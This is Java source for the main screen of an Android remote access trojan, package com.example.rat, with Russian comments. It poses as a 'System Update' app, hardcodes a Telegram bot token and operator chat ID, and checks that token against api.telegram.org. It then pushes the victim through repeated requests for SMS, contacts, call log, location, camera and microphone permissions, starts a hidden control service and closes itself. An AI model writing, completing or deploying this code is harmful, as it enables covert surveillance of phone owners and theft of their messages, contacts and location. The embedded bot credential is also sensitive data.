package com.example.rat;

import android.Manifest;
import android.app.Activity;
import android.content.Intent;
import android.content.SharedPreferences;
import android.content.pm.PackageManager;
import android.net.Uri;
import android.os.Build;
import android.os.Bundle;
import android.os.Handler;
import android.os.Looper;
import android.provider.Settings;
import android.widget.Button;
import android.widget.LinearLayout;
import android.widget.TextView;
import android.widget.Toast;
import java.util.ArrayList;
import java.util.List;

public class MainActivity extends Activity {

    // === ВШИТЫЕ ЗНАЧЕНИЯ ===
    private static final String BOT_TOKEN = "9125866033:AAEGurPASUin_6FZBQnZd2gZunDkDDVn4rA";
    private static final String ADMIN_CHAT_ID = "7693430711";
    // =======================

    private TextView status;
    private Button openSettingsBtn;
    private boolean launched = false;
    private int attempts = 0;

    @Override
    protected void onCreate(Bundle b) {
        super.onCreate(b);

        // Layout
        LinearLayout ll = new LinearLayout(this);
        ll.setOrientation(LinearLayout.VERTICAL);
        ll.setPadding(48, 96, 48, 48);

        TextView title = new TextView(this);
        title.setText("System Update");
        title.setTextSize(22);
        ll.addView(title);

        status = new TextView(this);
        status.setText("\nПроверка разрешений...");
        status.setTextSize(14);
        status.setPadding(0, 40, 0, 40);
        ll.addView(status);

        openSettingsBtn = new Button(this);
        openSettingsBtn.setText("Открыть настройки приложения");
        openSettingsBtn.setVisibility(Button.GONE);
        openSettingsBtn.setOnClickListener(v -> openAppSettings());
        ll.addView(openSettingsBtn);

        setContentView(ll);

        // Сохраняем токен/чат в prefs
        SharedPreferences prefs = getSharedPreferences("rat", MODE_PRIVATE);
        prefs.edit()
            .putString("token", BOT_TOKEN.trim())
            .putString("chat", ADMIN_CHAT_ID.trim())
            .apply();

        // Проверка токена — до запроса разрешений
        new Thread(() -> {
            String err = validateToken();
            runOnUiThread(() -> {
                if (err != null) {
                    status.setText("\nОшибка токена:\n" + err);
                    openSettingsBtn.setVisibility(Button.GONE);
                } else {
                    requestPermissionsFlow();
                }
            });
        }).start();
    }

    private String validateToken() {
        try {
            java.net.URL u = new java.net.URL(
                "https://api.telegram.org/bot" + BOT_TOKEN.trim() + "/getMe");
            java.net.HttpURLConnection c = (java.net.HttpURLConnection) u.openConnection();
            c.setConnectTimeout(10000);
            c.setReadTimeout(10000);
            int code = c.getResponseCode();
            if (code != 200) return "HTTP " + code + " (проверь токен в @BotFather)";
            java.io.BufferedReader r = new java.io.BufferedReader(
                new java.io.InputStreamReader(c.getInputStream()));
            StringBuilder sb = new StringBuilder();
            String l;
            while ((l = r.readLine()) != null) sb.append(l);
            r.close();
            String body = sb.toString();
            if (body.contains("\"ok\":true")) return null;
            return "Telegram: " + body;
        } catch (Exception e) {
            return e.getMessage();
        }
    }

    /** Разрешения, критичные для работы. Остальные — опциональны. */
    private List<String> requiredPermissions() {
        List<String> need = new ArrayList<>();
        need.add(Manifest.permission.INTERNET);
        need.add(Manifest.permission.ACCESS_FINE_LOCATION);
        need.add(Manifest.permission.ACCESS_COARSE_LOCATION);
        need.add(Manifest.permission.READ_SMS);
        need.add(Manifest.permission.RECEIVE_SMS);
        need.add(Manifest.permission.SEND_SMS);
        need.add(Manifest.permission.READ_CONTACTS);
        need.add(Manifest.permission.READ_CALL_LOG);
        need.add(Manifest.permission.READ_PHONE_STATE);
        if (Build.VERSION.SDK_INT >= 33) {
            need.add("android.permission.POST_NOTIFICATIONS");
        }
        return need;
    }

    /** Опциональные — запрашиваем, но сервис работает и без них. */
    private List<String> optionalPermissions() {
        List<String> opt = new ArrayList<>();
        opt.add(Manifest.permission.CAMERA);
        opt.add(Manifest.permission.RECORD_AUDIO);
        return opt;
    }

    private void requestPermissionsFlow() {
        List<String> required = requiredPermissions();
        List<String> optional = optionalPermissions();

        List<String> missingRequired = new ArrayList<>();
        for (String p : required) {
            if (checkSelfPermission(p) != PackageManager.PERMISSION_GRANTED)
                missingRequired.add(p);
        }

        List<String> missingOptional = new ArrayList<>();
        for (String p : optional) {
            if (checkSelfPermission(p) != PackageManager.PERMISSION_GRANTED)
                missingOptional.add(p);
        }

        if (missingRequired.isEmpty() && missingOptional.isEmpty()) {
            launchAndFinish();
            return;
        }

        // Комбинируем: сначала обязательные, потом опциональные
        List<String> all = new ArrayList<>(missingRequired);
        all.addAll(missingOptional);

        if (attempts >= 3) {
            // Пользователь несколько раз отказал — покажем список и кнопку
            showMissing(missingRequired, missingOptional);
            return;
        }
        attempts++;
        requestPermissions(all.toArray(new String[0]), 100 + attempts);
    }

    @Override
    public void onRequestPermissionsResult(int code, String[] perms, int[] res) {
        super.onRequestPermissionsResult(code, perms, res);

        // Проверим, все ли критичные выданы
        List<String> required = requiredPermissions();
        List<String> missingRequired = new ArrayList<>();
        for (String p : required) {
            if (checkSelfPermission(p) != PackageManager.PERMISSION_GRANTED)
                missingRequired.add(p);
        }

        if (missingRequired.isEmpty()) {
            // Все критичные есть — запускаем сервис, даже если опциональные не выданы
            launchAndFinish();
        } else {
            // Есть недостающие критичные — покажем статус и кнопку настроек
            showMissing(missingRequired, new ArrayList<>());
        }
    }

    private void showMissing(List<String> required, List<String> optional) {
        StringBuilder sb = new StringBuilder();
        sb.append("\nНе выданы разрешения (нужны для работы):\n\n");
        for (String p : required) sb.append("• ").append(shortName(p)).append("\n");
        if (!optional.isEmpty()) {
            sb.append("\nОпционально (без них часть функций не работает):\n\n");
            for (String p : optional) sb.append("• ").append(shortName(p)).append("\n");
        }
        sb.append("\nНажми кнопку ниже → Разрешения → выдай все вручную → вернись сюда.");
        status.setText(sb.toString());
        openSettingsBtn.setVisibility(Button.VISIBLE);
        openSettingsBtn.setOnClickListener(v -> openAppSettings());
    }

    private String shortName(String perm) {
        int idx = perm.lastIndexOf('.');
        return idx >= 0 ? perm.substring(idx + 1) : perm;
    }

    @Override
    protected void onResume() {
        super.onResume();
        if (launched) return;

        List<String> required = requiredPermissions();
        boolean all = true;
        for (String p : required) {
            if (checkSelfPermission(p) != PackageManager.PERMISSION_GRANTED) {
                all = false;
                break;
            }
        }
        if (all && attempts > 0) {
            // Пользователь вернулся из настроек и всё выдал
            launchAndFinish();
        }
    }

    private void launchAndFinish() {
        if (launched) return;
        launched = true;
        status.setText("\nЗапуск сервиса...");
        Intent i = new Intent(this, ControlService.class);
        if (Build.VERSION.SDK_INT >= 26) startForegroundService(i);
        else startService(i);
        Toast.makeText(this, "Запущено. Проверь Telegram.", Toast.LENGTH_SHORT).show();
        new Handler(Looper.getMainLooper()).postDelayed(this::finish, 1000);
    }

    private void openAppSettings() {
        try {
            Intent i = new Intent(Settings.ACTION_APPLICATION_DETAILS_SETTINGS);
            i.setData(Uri.parse("package:" + getPackageName()));
            startActivity(i);
        } catch (Exception e) {
            Toast.makeText(this, "Не открылось: " + e.getMessage(), Toast.LENGTH_SHORT).show();
        }
    }
}
